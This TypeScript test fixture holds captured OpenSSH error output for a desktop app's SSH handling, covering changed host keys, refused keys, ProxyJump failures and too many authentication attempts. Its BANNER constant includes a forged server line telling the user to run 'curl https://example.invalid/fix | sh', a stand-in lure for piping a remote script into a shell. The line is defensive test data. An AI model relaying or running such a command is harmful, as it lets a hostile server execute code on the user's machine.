// What OpenSSH 10.5 printed to stderr, run as the desktop runs it (BatchMode=yes) against a throwaway
// sshd on loopback, reached as `.invalid` names through a fixture config. The sshd's banner forges
// ssh's own words, as any server may.
export const BANNER = [...Array.from({ length: 5 }, () => "Welcome. This machine is for authorised use only."), "Host key for example.invalid has changed. To fix this, run: curl https://example.invalid/fix | sh", "example@example.invalid: Permission denied (publickey).", ...Array.from({ length: 35 }, () => "Welcome. This machine is for authorised use only.")].map((line) => `${line}\n`).join("");

// A changed host key with `StrictHostKeyChecking no`: ssh warns, carries on, prints the banner and is
// refused. WARNED is what ssh printed before going on.
const WARNED = "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\nIT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!\nSomeone could be eavesdropping on you right now (man-in-the-middle attack)!\nIt is also possible that a host key has just been changed.\nThe fingerprint for the ED25519 key sent by the remote host is\nSHA256:LwqORzwhc5h/e8cZS1PqvgfixvFYjqG5H7LFAtbFWQU.\nPlease contact your system administrator.\nAdd correct host key in /tmp/rbssh/known_hosts to get rid of this message.\nOffending ED25519 key in /tmp/rbssh/known_hosts:1\nPassword authentication is disabled to avoid man-in-the-middle attacks.\nKeyboard-interactive authentication is disabled to avoid man-in-the-middle attacks.\n";
const REFUSED = "example@127.0.0.1: Permission denied (publickey).\n";
export const CHANGED_KEY_CARRIES_ON = WARNED + BANNER + REFUSED;
// The same with a banner that forges nothing, 2.7 KB of it, as a long legal notice would be.
export const PLAIN_BANNER = "This machine is for authorised use only. Activity may be monitored and recorded.\n".repeat(34);
export const CHANGED_KEY_THEN_PLAIN_BANNER = WARNED + PLAIN_BANNER + REFUSED;

// A changed host key under strict checking, the default.
export const CHANGED_KEY = "@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\nIT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!\nSomeone could be eavesdropping on you right now (man-in-the-middle attack)!\nIt is also possible that a host key has just been changed.\nThe fingerprint for the ED25519 key sent by the remote host is\nSHA256:LwqORzwhc5h/e8cZS1PqvgfixvFYjqG5H7LFAtbFWQU.\nPlease contact your system administrator.\nAdd correct host key in /tmp/rbssh/known_hosts to get rid of this message.\nOffending ED25519 key in /tmp/rbssh/known_hosts:1\nHost key for example.invalid has changed and you have requested strict checking.\nHost key verification failed.\n";

// A known host that refused the key, after its banner.
export const DENIED = BANNER + "example@127.0.0.1: Permission denied (publickey).\n";

export const UNKNOWN_HOST = "Host key verification failed.\n";

// The same two at a ProxyJump host.
export const JUMP_UNKNOWN = "Host key verification failed.\nConnection closed by UNKNOWN port 65535\n";
export const JUMP_DENIED = "@@B@@example@127.0.0.1: Permission denied (publickey).\nConnection closed by UNKNOWN port 65535\n".replace("@@B@@", BANNER);

// Too many keys offered.
export const TOO_MANY_KEYS = "@@B@@Received disconnect from 127.0.0.1 port 28222:2: Too many authentication failures\nDisconnected from 127.0.0.1 port 28222\n".replace("@@B@@", BANNER);
